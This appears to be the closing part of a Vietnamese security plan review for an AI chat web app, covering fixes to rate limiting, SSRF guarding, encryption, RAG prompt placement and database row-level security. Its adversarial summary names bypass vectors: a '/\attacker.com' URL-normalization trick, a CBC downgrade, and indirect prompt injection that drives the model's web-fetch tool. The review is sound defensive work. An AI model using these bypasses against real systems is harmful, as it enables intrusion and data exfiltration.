|  3  | `RISK_DISMISSED` |   `N/A`   | `src/lib/core/rateLimit.ts:212-224`                                     | `[SRC]` `src/lib/core/rateLimit.ts:212-224`, `src/lib/core/ssrfGuard.server.ts:223-277`, `src/lib/core/encryption.ts:83-89`, `src/lib/core/brandedTypes.ts:75-77`, `src/app/api/messages/validators.ts:137-172`                                                                                              | **D1-F03..D1-F07 — Hợp đồng rate limit override, stream byte-cap, DNS-pinned TLS và strict GCM khớp mã nguồn thật**: `consumeRateLimit(key, override)` hỗ trợ sẵn `{ limit, windowSeconds }` với khóa tách bạch theo từng ngưỡng; `readBoundedJsonBody` dùng mẫu `Buffer.concat(chunks, totalBytes).toString("utf8")` đã chứng minh chạy sạch trong Vitest trên `NextRequest` (tương tự `messages/validators.ts:137-172`) kèm fallback `req.text()`; `fetchPinnedHttpsGet` ghim IP + SNI + `rejectUnauthorized: true` + `"Accept-Encoding": "identity"` + `res.destroy()` trên non-2xx; `decryptEncryptedText` thêm chốt `isGcmEncryptedText()` mà không ảnh hưởng caller `decryptText()` cũ.        |
|  4  | `RISK_DISMISSED` |   `N/A`   | `src/app/api/chat-stream/chatStreamCore.ts:346-386`                     | `[SRC]` `chatStreamCore.ts:346-386`, `chatStreamCore.ts:1092-1114`, `src/lib/features/local-llm/strataContextFit.ts:69-94`, `src/app/api/chat-stream/streaming/openuncensored-stream.ts:47`, `src/app/api/chat-stream/streaming/anthropic-stream.ts:175-196`                                                 | **D2-F01, D2-F02, D2-F08, D2-F10 — Đưa khối RAG sang `user` context part tương thích đủ cả 6 provider stream & Composite Cache**: Xác minh `strataContextFit.ts:69-94`, `openuncensored-stream.ts:47`, `venice-stream.ts:46`, `anthropic-message-mapper` và `gemini-stream` đều ghép chuẩn nhiều phần `{ text }` trong cùng một message `role: "user"`; Composite Cache (`chatStreamCore.ts:1096`) vẫn bỏ qua khi `ragSources.length > 0` và băm ổn định `RAG_EMPTY_HIT_NOTICE` tĩnh ở nhánh empty-hit; `web_fetch_20250910` được khóa đúng theo `enableWebSearch && WEB_SEARCH_AVAILABLE`; trần `MAX_TOOL_CALLS_PER_ROUND = 8` bảo toàn 1:1 cặp `tool_use`/`tool_result` trên cả 4 vòng lặp stream. |
|  5  | `RISK_DISMISSED` |   `N/A`   | `supabase/migrations/20260928180000_unify_gemini_embedding_2.sql:51-86` | `[SRC]` `20260928180000_unify_gemini_embedding_2.sql:51-86`, `supabase/migrations/20261012000000_rls_security_audit_cycle_2.sql:17-23`, `scripts/verify-security-guards.mjs:524-621`, `src/types/database.types.ts:861-891`                                                                                  | **D2-F06 — Migration SQL khớp chính xác chữ ký overload thực tế và vượt `SG-07`**: `DROP FUNCTION IF EXISTS` khớp đúng 2 overload hiện hành (`match_project_knowledge(UUID, VECTOR, DOUBLE PRECISION, INTEGER)` arity 4 và `get_project_storage_bytes(UUID)` arity 1), tạo mới arity 5 & 2 có `SECURITY DEFINER` + `SET search_path` + join `public.projects p ON ... AND p.user_id = p_user_id` + `REVOKE/GRANT service_role`; danh sách Mục 5 đã khai báo đủ `src/types/database.types.ts`, `scripts/verify-rls-negative-probe.ts`, `docs/database-schema.md`, `docs/security.md` và `docs/CHANGELOG.md` cho Plan Scope Guard V3.1.                                                                |
|  6  | `RISK_DISMISSED` |   `N/A`   | `tests/architecture/fitness.test.ts:34-48`                              | `[SRC]` `tests/architecture/fitness.test.ts:34-48`, `src/app/features/chat/components/BubbleMarkdown.tsx:151-189`, `src/app/features/novelcrafter/components/WorkshopMessageMarkdown.tsx:18-63`, `[CMD]` `git grep` xác nhận 0 khóa trùng tên cho `markdownExternalImageBlocked`/`markdownOpenExternalImage` | **D2-F03, D2-F09 & Plan Scope Guard — Vị trí `SafeMarkdownImage` và `promptSanitization` đạt chuẩn `AF-01`/`AF-06` và manifest đầy đủ**: Đặt `SafeMarkdownImage.tsx` tại `src/app/components/` và `promptSanitization.ts` tại `src/lib/utils/` không vi phạm `AF-01..AF-06`; toàn bộ tệp thực thi & tệp test co-located (kể cả `src/types/database.types.ts`, `docs/CHANGELOG.md`, `envValidation.test.ts`, `chatStreamHelpers.test.ts`, 15 route tests) đã khai báo đầy đủ trong Mục 5 (báo cáo snapshot `docs/audits/2026-12-30/*.md` nằm trong Out of Scope không chỉnh sửa).                                                                                                                     |
|  7  | `DEFECT`         | `[MINOR]` | `src/lib/utils/xssProtection.ts:26-52`                                  | `[SRC]` `src/lib/utils/xssProtection.ts:26-52`, `src/app/features/chat/components/BubbleMarkdown.tsx:151-161`                                                                                                                                                                                                | **Lưu ý tách biên client/server cho `xssProtection.ts` (advisory, không chặn duyệt)**: Khi triển khai `D2-F03`, giữ hằng `DEFAULT_ALLOWED_MARKDOWN_IMAGE_ORIGINS` định nghĩa trực tiếp trong `src/lib/utils/xssProtection.ts` (đúng như Mục 5), **tuyệt đối không** import hằng `DEFAULT_SUPABASE_IMAGE_ORIGIN` từ `src/lib/config/csp.ts` vì `csp.ts` nạp `node:crypto` trong khi `xssProtection.ts` được bundle vào client components (`BubbleMarkdown.tsx`, `SafeMarkdownImage.tsx`).                                                                                                                                                                                                             |

#### Mental Simulation & Adversarial Summary

- **S1 — Build & Packaging**: `next.config.ts`, `src/proxy.ts`, async `RootLayout` (`await headers()`), và `ThemeProvider` (`nonce`) tương thích hoàn toàn Next.js `16.5.3` / React `19.2.3` và vượt `SG-01..SG-11`; không có route `force-static` bị phá vỡ.
- **S2 — Runtime Lifecycle & Resource Cleanup**: `fetchPinnedHttpsGet` (`res.destroy()` non-2xx, fail-closed `Content-Encoding`, gỡ `AbortSignal`), `readBoundedJsonBody` (`reader.cancel()` + `releaseLock()` + decode UTF-8 1 lần), và chuỗi `applyRAGContext` -> ngân sách token -> `resolveGoogleWorkspaceLinks` không rò tài nguyên hay lệch bộ nhớ.
- **S3 — Database & Migration**: Migration `20261230133000_rag_rpc_user_ownership.sql` idempotent trong `BEGIN; ... COMMIT;`, khớp chuẩn `SG-07`, có fallback `DbPushMissingLocalError`, kiểm tra `pg_proc` read-only và đồng bộ `npm run db:types`.
- **S4 — Concurrency, Quota & State**: 18 nhóm rate limit tách khóa sạch tránh khóa oan chéo phương thức; `useConversation(isAuthed && !isPendingAccess)` + tắt SWR retry `401/403` giữ màn hình chờ duyệt sạch tuyệt đối; `chat-stream` vẫn hoàn trả quota tự động khi `readBoundedJsonBody` trả 413.
- **S5 — Security & Adversarial Bypass**: Xác minh độc lập chặn kín toàn bộ 17 phát hiện (`D1-F01..D1-F07`, `D2-F01..D2-F10`), bao gồm vector bypass prefetch zero-CSP (`D1-F02`), `/\attacker.com` WHATWG URL normalization (`D2-F03`), non-clickable unsafe image fallback, CBC downgrade (`D1-F05`), và indirect prompt injection -> `web_fetch_20250910` (`D2-F01`+`D2-F02`).
- **S6 — Scope & Governance Cap**: Toàn bộ tệp mã nguồn, migration, types, test co-located và tài liệu sống trong phạm vi thực thi đều đã khai báo đầy đủ trong Mục 5 cho Plan Scope Guard V3.1; `verify-docs.mjs --strict-shorthand` PASS 5/5.

[PLAN_APPROVED]
